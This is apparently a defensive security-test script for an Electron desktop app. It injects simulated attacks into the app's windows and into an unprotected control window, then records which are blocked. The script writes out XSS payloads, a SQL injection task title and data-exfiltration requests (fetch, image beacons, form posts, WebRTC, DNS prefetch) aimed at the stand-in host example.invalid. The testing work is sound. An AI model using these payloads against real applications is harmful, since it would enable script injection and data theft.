/**
 * 页面安全检查：启动真实的应用，在页面里模拟攻击，看有没有被拦下（项目报告 3.4 节的依据）。
 *
 * 怎么运行
 *   npm run build && node scripts/security-check.mjs
 *
 * 做法
 *   1. 用临时数据目录启动 out/ 里构建好的应用，从只开在本机的调试端口连进主窗口和桌面窗口，执行 ATTACKS；
 *   2. 同时启动一个没有任何防护的空白窗口（对照）跑同样的 ATTACKS。对照里得手、应用里被拦下，这一项才算数；
 *   3. 另有四项只在应用里试：回复里的 HTML、任务名里的 SQL、明文的模型地址、把模型地址改到别的服务器。
 * 攻击脚本是从调试端口直接放进页面的，等于假定“已经有恶意脚本在页面里运行”，看它还能做到什么。
 * 外部地址一律用 example.invalid（保留域名，解析不到），不会连到真的网站；不碰正式数据，跑完删掉临时目录。
 * WebRTC 那一项的目标是这个脚本在本机回环地址上开的端口，DNS 预解析那一项看应用自己的网络日志（--log-net-log）里有没有去解析。
 * 这两项现在拦不下（内容安全策略管不到，见项目报告 3.4 节），在 ATTACKS 里标了 known：照样试、照样记“没拦下”，只是不算新出的问题。
 * 启动时给主进程加一个钩子（HOOK）：应用要是把地址交给系统浏览器、或者弹系统对话框，钩子只记下来——
 * 浏览器不会真的打开，对话框一律代答“取消”。
 *
 * 输出   evidence/security/check_<平台>.json：每一项试了什么、两个窗口拦没拦下、对照得没得手
 * 退出码：没拦下的只有标了 known 的那几项 → 0；有别的没拦下 → 1。
 */
import { spawn } from 'node:child_process'
import { createSocket } from 'node:dgram'
import { createServer } from 'node:net'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { DatabaseSync } from 'node:sqlite'
import { tmpdir } from 'node:os'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath, pathToFileURL } from 'node:url'

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..')
const require = createRequire(import.meta.url)
const electron = require('electron')
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const EXT = 'https://example.invalid/'

const tmp = mkdtempSync(join(tmpdir(), 'gsd-security-'))
const local = (name, text) => (writeFileSync(join(tmp, name), text), pathToFileURL(join(tmp, name)).href)
const FILES = {
  secret: local('secret.txt', 'SECRET-42'),
  script: local('other.js', 'window.__hit = 1'),
  page: local('other.html', '<!doctype html><title>other</title>'),
}

/** 主进程的钩子：交给系统浏览器的地址、弹出的系统对话框都只记到 file 里；对话框代答“取消” */
const HOOK = (file) => `const { appendFileSync } = require('node:fs')
const electron = require('electron')
const note = (kind, text) => appendFileSync(${JSON.stringify(file)}, JSON.stringify({ kind, text: String(text) }) + '\\n')
electron.shell.openExternal = (url) => (note('open', url), Promise.resolve())
electron.dialog.showMessageBox = (...args) => {
  const o = args.find((a) => a && typeof a === 'object' && 'message' in a) ?? {}
  note('dialog', [o.message, o.detail].filter(Boolean).join(' '))
  return Promise.resolve({ response: o.cancelId ?? 0, checkboxChecked: false })
}
`

/** 页面里用的两个小工具 */
function helpers() {
  /** 做一件事，看里面的脚本有没有运行起来 */
  window.__ran = async (act) => {
    window.__hit = 0
    act()
    await new Promise((r) => setTimeout(r, 300))
    return window.__hit === 1
  }
  /** 做一件会连外部网站的事：收到“被内容安全策略拦下”的通知是 false，没拦（请求放出去了）是 true */
  window.__letOut = (act) =>
    new Promise((ok) => {
      const on = (e) => String(e.blockedURI).includes('example.invalid') && done(false)
      const done = (v) => (removeEventListener('securitypolicyviolation', on), ok(v))
      addEventListener('securitypolicyviolation', on)
      setTimeout(() => done(true), 600)
      act()
    })
}

/** run：在页面里执行，返回 true = 得手；leave：执行以后看页面有没有被带走。control: false 的对照里没有这一项 */
const ATTACKS = [
  { group: '外来内容', name: '插入一段脚本', run: () => window.__ran(() => document.body.append(Object.assign(document.createElement('script'), { textContent: 'window.__hit = 1' }))) },
  { group: '外来内容', name: '在图片的出错事件里带脚本', run: () => window.__ran(() => document.body.append(Object.assign(document.createElement('div'), { innerHTML: '<img src="data:," onerror="window.__hit = 1">' }))) },
  { group: '外来内容', name: '把一段文字当代码执行', run: () => window.__ran(() => { try { (0, eval)('window.__hit = 1') } catch { /* 被拦下 */ } }) },
  { group: '外来内容', name: '加载外部网站的脚本', run: (a) => window.__letOut(() => document.body.append(Object.assign(document.createElement('script'), { src: a.ext + 'x.js' }))) },
  { group: '外来内容', name: '嵌入外部网页', run: (a) => window.__letOut(() => document.body.append(Object.assign(document.createElement('iframe'), { src: a.ext + 'frame' }))) },
  { group: '带出数据', name: '向外部网站发请求', run: (a) => window.__letOut(() => void fetch(a.ext + 'fetch', { method: 'POST', mode: 'no-cors', body: 'data' }).catch(() => {})) },
  { group: '带出数据', name: '用图片地址带出数据', run: (a) => window.__letOut(() => (new Image().src = a.ext + 'i?d=data')) },
  { group: '带出数据', name: '把表单提交到外部网站', leave: (a) => { const f = Object.assign(document.createElement('form'), { method: 'post', action: a.ext + 'form' }); document.body.append(f); f.submit() } },
  { group: '带出数据', name: '把页面换成外部网站', leave: (a) => { location.href = a.ext + 'nav' } },
  { group: '带出数据', name: '在应用里打开新窗口', open: true },
  { group: '带出数据', name: '让系统浏览器打开带数据的网页链接', openExt: true },
  { group: '带出数据', name: '用 WebRTC 往外发数据', rtc: true, known: true },
  { group: '带出数据', name: '用 DNS 预解析往外发数据', dns: true, known: true },
  { group: '碰到电脑', name: '调用 Node.js', run: () => typeof require !== 'undefined' || typeof process !== 'undefined' },
  { group: '碰到电脑', name: '调用没有登记的通道', control: false, run: () => window.gsd.invoke('fs:readFile', 'x').then(() => true, (e) => !/没有这个通道/.test(e.message)) },
  { group: '碰到电脑', name: '读本机的其他文件', run: (a) => fetch(a.files.secret).then((r) => r.text()).then((t) => t === 'SECRET-42', () => false) },
  { group: '碰到电脑', name: '运行本机其他位置的脚本', run: (a) => window.__ran(() => document.body.append(Object.assign(document.createElement('script'), { src: a.files.script }))) },
  { group: '碰到电脑', name: '把页面换成本机的其他网页', leave: (a) => { location.href = a.files.page } },
]

/** 启动 Electron，返回调试端口上的页面列表 */
async function launch(name, args, env = {}) {
  const file = join(tmp, `${name}.noted.jsonl`)
  const hook = join(tmp, `${name}.hook.cjs`)
  writeFileSync(hook, HOOK(file))
  /** 钩子记下的：{ kind: 'open' | 'dialog', text } */
  const noted = () => (existsSync(file) ? readFileSync(file, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)) : [])
  const netlog = join(tmp, `${name}.netlog.json`)
  const child = spawn(electron, ['--remote-debugging-port=0', `--log-net-log=${netlog}`, '-r', hook, ...args], { env: { ...process.env, ...env }, stdio: ['ignore', 'ignore', 'pipe'] })
  const port = await new Promise((ok, no) => {
    let text = ''
    const timer = setTimeout(() => no(new Error('应用没有启动起来')), 20000)
    child.stderr.on('data', (d) => {
      const m = /DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//.exec((text += d))
      if (m) (clearTimeout(timer), ok(m[1]))
    })
  })
  const pages = async () => (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).filter((t) => t.type === 'page')
  /** 停掉；返回 true = 自己正常退出的（网络日志写完整了） */
  let stopped
  const stop = () =>
    (stopped ??= (async () => {
      const gone = new Promise((r) => child.once('exit', r))
      child.kill()
      if ((await Promise.race([gone.then(() => 'exit'), sleep(5000)])) === 'exit') return true
      child.kill('SIGKILL')
      return false
    })())
  /** 退出以后看：应用有没有去解析过这个主机名。只算域名解析的记录，这个名字出现在别处（比如被拦下的请求里）不算 */
  let lookups
  const resolved = (host) => {
    if (!lookups) {
      const text = readFileSync(netlog, 'utf8')
      let log
      try {
        log = JSON.parse(text)
      } catch {
        log = JSON.parse(text.replace(/,\s*$/, '') + ']}') // 结尾没写完时补上
      }
      const dns = new Set(Object.entries(log.constants.logEventTypes).filter(([k]) => /HOST_RESOLVER|^DNS_/.test(k)).map(([, v]) => v))
      lookups = log.events.filter((e) => dns.has(e.type)).map((e) => JSON.stringify(e.params ?? {}))
    }
    return lookups.some((p) => p.includes(host))
  }
  return { pages, stop, noted, resolved }
}

/** 在本机回环地址上开一个 UDP 端口、一个 TCP 端口，当作 WebRTC 要去找的服务器；hits() = 收到的包和连接数 */
async function listen() {
  let hits = 0
  const udp = createSocket('udp4').on('message', () => hits++)
  await new Promise((r) => udp.bind(0, '127.0.0.1', r))
  const tcp = createServer((s) => (hits++, s.on('error', () => {}), s.destroy()))
  await new Promise((r) => tcp.listen(0, '127.0.0.1', r))
  return { stun: `stun:127.0.0.1:${udp.address().port}`, turn: `turn:127.0.0.1:${tcp.address().port}?transport=tcp`, hits: () => hits, close: () => (udp.close(), tcp.close()) }
}

/** 等到有符合条件的页面，连上去；evaluate(函数, 参数) 在页面里执行 */
async function attach(app, match) {
  let target
  for (const end = Date.now() + 15000; !target && Date.now() < end; await sleep(150)) target = (await app.pages()).find((t) => match(t.url))
  if (!target) throw new Error('没有找到要检查的窗口')
  const ws = new WebSocket(target.webSocketDebuggerUrl)
  await new Promise((ok, no) => ((ws.onopen = ok), (ws.onerror = () => no(new Error('连不上页面')))))
  const waiting = new Map()
  let id = 0
  ws.onmessage = (e) => {
    const m = JSON.parse(e.data)
    waiting.get(m.id)?.(m)
    waiting.delete(m.id)
  }
  const send = (method, params = {}) =>
    new Promise((ok, no) => {
      waiting.set(++id, (m) => (m.error ? no(new Error(m.error.message)) : ok(m.result)))
      ws.send(JSON.stringify({ id, method, params }))
    })
  // allowUnsafeEvalBlockedByCSP: false —— 不设的话调试端口会放行 eval，测不出策略
  const evaluate = async (fn, arg) => {
    const r = await send('Runtime.evaluate', { expression: `(${fn})(${JSON.stringify(arg ?? null)})`, awaitPromise: true, returnByValue: true, allowUnsafeEvalBlockedByCSP: false })
    if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description ?? r.exceptionDetails.text)
    return r.result.value
  }
  const until = async (fn, arg) => {
    for (const end = Date.now() + 15000; Date.now() < end; await sleep(150)) if (await evaluate(fn, arg).catch(() => false)) return
    throw new Error('页面没有准备好')
  }
  return { send, evaluate, until }
}

/** 在一个窗口里把 ATTACKS 跑一遍，返回 { hits: { 名字: 得手了没有 }, bridged: 换过去的网页能不能调用应用的通道 } */
async function attack(app, match, isApp, tag) {
  const page = await attach(app, match)
  const ready = () => page.until((needBridge) => document.readyState === 'complete' && document.body && (!needBridge || !!window.gsd), isApp)
  await ready()
  const arg = { ext: EXT, files: FILES }
  const home = await page.evaluate(() => location.href)
  const out = {}
  let bridged = false
  for (const a of ATTACKS) {
    if (!isApp && a.control === false) continue
    await page.evaluate(helpers)
    if (a.run) out[a.name] = await page.evaluate(a.run, arg)
    else if (a.open) {
      await page.evaluate((x) => void window.open(x.files.secret), arg)
      await sleep(700)
      out[a.name] = (await app.pages()).some((t) => t.url.endsWith('secret.txt'))
    } else if (a.openExt) {
      // 得手 = 地址被交给了系统浏览器（钩子记到了），或者应用自己开了一个窗口去打开它
      const had = (await app.pages()).length
      const url = `${EXT}open?d=data&w=${tag}`
      await page.evaluate((u) => void window.open(u), url)
      await sleep(700)
      out[a.name] = app.noted().some((n) => n.kind === 'open' && n.text === url) || (await app.pages()).some((t) => t.url === url) || (!isApp && (await app.pages()).length > had)
    } else if (a.rtc) {
      // 得手 = 这个脚本开的端口收到了包或者连接，或者应用去解析了脚本指定的“服务器”域名（数据可以编在域名里，退出以后从网络日志看）。
      // 主页面里没有这个接口时，从空白的内嵌框架里再拿一次
      const server = await listen()
      const host = `rtc-${tag}.example.invalid`
      await page
        .evaluate(async (s) => {
          const frame = document.body.appendChild(document.createElement('iframe'))
          const PC = window.RTCPeerConnection ?? frame.contentWindow.RTCPeerConnection
          const auth = { username: 'data', credential: 'data' }
          const pc = new PC({ iceServers: [{ urls: s.stun }, { urls: s.turn, ...auth }, { urls: `turn:${s.host}:3478?transport=tcp`, ...auth }] })
          pc.createDataChannel('x')
          await pc.setLocalDescription(await pc.createOffer())
          await new Promise((r) => setTimeout(r, 2500))
          pc.close()
          frame.remove()
        }, { stun: server.stun, turn: server.turn, host })
        .catch(() => {})
      out[a.name] = { sent: server.hits() > 0, host }
      server.close()
    } else if (a.dns) {
      // 得手 = 应用去解析了脚本指定的主机名（数据可以编在主机名里）。要等应用退出、网络日志写完才看得到，先记下主机名
      const host = `dns-${tag}.example.invalid`
      await page.evaluate((h) => void document.head.append(Object.assign(document.createElement('link'), { rel: 'dns-prefetch', href: `//${h}` })), host)
      await sleep(1200)
      out[a.name] = { host }
    } else {
      await page.evaluate(a.leave, arg).catch(() => {})
      await sleep(700)
      const now = await page.evaluate(() => location.href).catch(() => '')
      out[a.name] = now !== home
      if (now === home) continue
      if (isApp) bridged ||= await page.evaluate(() => (window.gsd ? window.gsd.invoke('todo:tasks').then(() => true, () => false) : false)).catch(() => false)
      await page.send('Page.navigate', { url: home })
      await sleep(300)
      await ready()
    }
  }
  return { hits: out, bridged }
}

/** 只在应用里有的四项 */
async function appOnly(app) {
  const page = await attach(app, (u) => u.includes('index.html') && !u.includes('#/desktop'))
  const out = []
  const db = new DatabaseSync(join(tmp, 'data', 'gongshengdao.db'))
  const tables = () => db.prepare("SELECT count(*) AS n FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'").get().n

  const before = tables()
  const title = "作业'); DROP TABLE task; --"
  const got = await page.evaluate(async (t) => {
    await window.gsd.invoke('todo:saveTask', { title: t, kind: 'flexible', estimateMin: 30 })
    return (await window.gsd.invoke('todo:tasks')).map((x) => x.title ?? x.task?.title)
  }, title)
  out.push({ name: '任务名里带 SQL 语句', ok: got.includes(title) && tables() === before, detail: `原样存下，数据库仍是 ${tables()} 张表` })

  const refused = await page.evaluate(async (u) => {
    const { config } = await window.gsd.invoke('model:getConfig')
    return window.gsd.invoke('model:setConfig', { ...config, deepseek: { ...config.deepseek, baseUrl: u } }).then(() => '', (e) => e.message)
  }, 'http://example.invalid/v1')
  out.push({ name: '把模型地址改成明文的 http', ok: /https/.test(refused), detail: refused.replace(/^.*Error: /, '') })

  const evil = '你好<img src="data:," onerror="window.__chat = 1"><script>window.__chat = 1</script>'
  db.prepare("INSERT INTO chat_message (persona, role, content, created_at) VALUES ('elaina', 'assistant', ?, ?)").run(evil, Date.now())
  db.close()
  await page.evaluate(() => window.gsd.invoke('onboarding:finish', true).then(() => void (location.hash = '#/')))
  await page.send('Page.reload')
  await page.until((t) => [...document.querySelectorAll('.bubble')].some((b) => b.textContent.includes(t)), evil)
  const shown = await page.evaluate((t) => {
    const b = [...document.querySelectorAll('.bubble')].find((x) => x.textContent.includes(t))
    return { tags: b.querySelectorAll('img, script').length, ran: window.__chat === 1 }
  }, evil)
  out.push({ name: '人物的回复里带 HTML 和脚本', ok: shown.tags === 0 && !shown.ran, detail: '整段当文字显示，没有生成图片和脚本' })

  // 地址合法（https），但不是原来的服务器：得手 = 没有人确认，地址就改了，以后的聊天内容会发到那里
  const other = `${EXT}v1`
  const mark = app.noted().length
  const moved = await page.evaluate(async (u) => {
    const { config } = await window.gsd.invoke('model:getConfig')
    const call = window.gsd.invoke('model:setConfig', { ...config, deepseek: { ...config.deepseek, baseUrl: u } }).then(() => '', (e) => e.message)
    const said = await Promise.race([call, new Promise((r) => setTimeout(() => r('还在等确认'), 3000))])
    return { said, now: (await window.gsd.invoke('model:getConfig')).config.deepseek.baseUrl }
  }, other)
  const asked = app.noted().slice(mark).some((n) => n.kind === 'dialog' && n.text.includes('example.invalid'))
  out.push({
    name: '把模型地址改到别的服务器',
    ok: moved.now !== other,
    detail: moved.now === other ? '没有任何确认，地址就改了' : asked ? '应用弹出系统对话框要用户确认（检查时代答“取消”），地址没有改' : `地址没有改：${moved.said.replace(/^.*Error: /, '')}`,
  })
  return out
}

let app, control
try {
  if (!existsSync(join(root, 'out', 'main', 'index.js'))) throw new Error('还没有构建，先运行 npm run build')
  local('package.json', '{ "name": "control", "main": "main.js" }')
  local('blank.html', '<!doctype html><title>blank</title><body>对照')
  local('main.js', `const { app, BrowserWindow } = require('electron')
app.whenReady().then(() => new BrowserWindow({ width: 480, height: 300, webPreferences: { nodeIntegration: true, contextIsolation: false, sandbox: false } }).loadFile('blank.html'))`)
  ;[app, control] = await Promise.all([
    launch('app', [root], { GSD_USER_DATA: join(tmp, 'data'), GSD_DESKTOP: 'window', GSD_WATCHDOG: '0', GSD_MEDIA_DIR: join(tmp, 'nomedia') }),
    launch('control', [tmp]),
  ])
  const [main, desktop, bare] = await Promise.all([
    attack(app, (u) => u.includes('index.html') && !u.includes('#/desktop'), true, 'main'),
    attack(app, (u) => u.includes('#/desktop'), true, 'desktop'),
    attack(control, (u) => u.endsWith('blank.html'), false, 'control'),
  ])
  const extra = await appOnly(app)
  // 要看域名解析的那两项：应用正常退出以后，从它的网络日志里看
  if (!(await app.stop()) || !(await control.stop())) throw new Error('应用没有正常退出，网络日志可能不全')
  for (const [w, a] of [[main, app], [desktop, app], [bare, control]]) for (const [name, hit] of Object.entries(w.hits)) if (hit && typeof hit === 'object') w.hits[name] = hit.sent === true || a.resolved(hit.host)
  const word = (hit) => (hit === undefined ? '不适用' : hit ? '得手' : '拦下')
  const checks = ATTACKS.map(({ group, name, known }) => {
    const [m, d, b] = [main, desktop, bare].map((w) => w.hits[name])
    return { group, name, main: word(m), desktop: word(d), control: word(b), ok: !m && !d && b !== false, ...(known ? { known: true } : {}) }
  })
  if (main.bridged || desktop.bridged) checks.at(-1).detail = '换过去的网页还能调用应用的通道'
  const all = [...checks, ...extra]
  const failed = all.filter((c) => !c.ok)
  const knownGaps = failed.filter((c) => c.known).map((c) => c.name)
  const result = {
    at: new Date().toISOString(),
    platform: process.platform,
    electron: require('electron/package.json').version,
    ok: all.every((c) => c.ok),
    summary: `${all.length} 项，拦下 ${all.length - failed.length} 项`,
    knownGaps,
    note: 'main / desktop 是应用的主窗口和桌面窗口，control 是没有防护的空白窗口；ok = 两个窗口都拦下、而且对照里得手。knownGaps 是已经知道、还没有处理的（项目报告 3.4 节）。检查时主进程带一个钩子：交给系统浏览器的地址、系统对话框都只记录，浏览器不会真的打开，对话框代答“取消”。WebRTC 一项的目标是检查脚本在本机开的端口，要看域名解析的两项看应用自己的网络日志',
    checks,
    appOnly: extra,
  }
  const file = join(root, 'evidence', 'security', `check_${process.platform}.json`)
  mkdirSync(dirname(file), { recursive: true })
  writeFileSync(file, JSON.stringify(result, null, 2) + '\n')
  for (const c of checks) console.log(`${c.ok ? '通过' : c.known ? '已知' : '没过'}  ${c.group}  ${c.name}：主窗口${c.main}、桌面窗口${c.desktop}、对照${c.control}${c.detail ? `（${c.detail}）` : ''}${c.ok && c.known ? '（原来标着 known，现在拦下了，可以把标记去掉）' : ''}`)
  for (const c of extra) console.log(`${c.ok ? '通过' : '没过'}  应用  ${c.name}：${c.detail}`)
  console.log(`${result.summary}${knownGaps.length ? `（没拦下的里有 ${knownGaps.length} 项是已知的）` : ''} → evidence/security/check_${process.platform}.json`)
  process.exitCode = failed.length === knownGaps.length ? 0 : 1
} catch (e) {
  console.error('检查没有做完：', e instanceof Error ? e.message : e)
  process.exitCode = 1
} finally {
  await Promise.all([app?.stop(), control?.stop()])
  rmSync(tmp, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }) // Windows 上文件可能还被占用一会儿
}
process.exit()
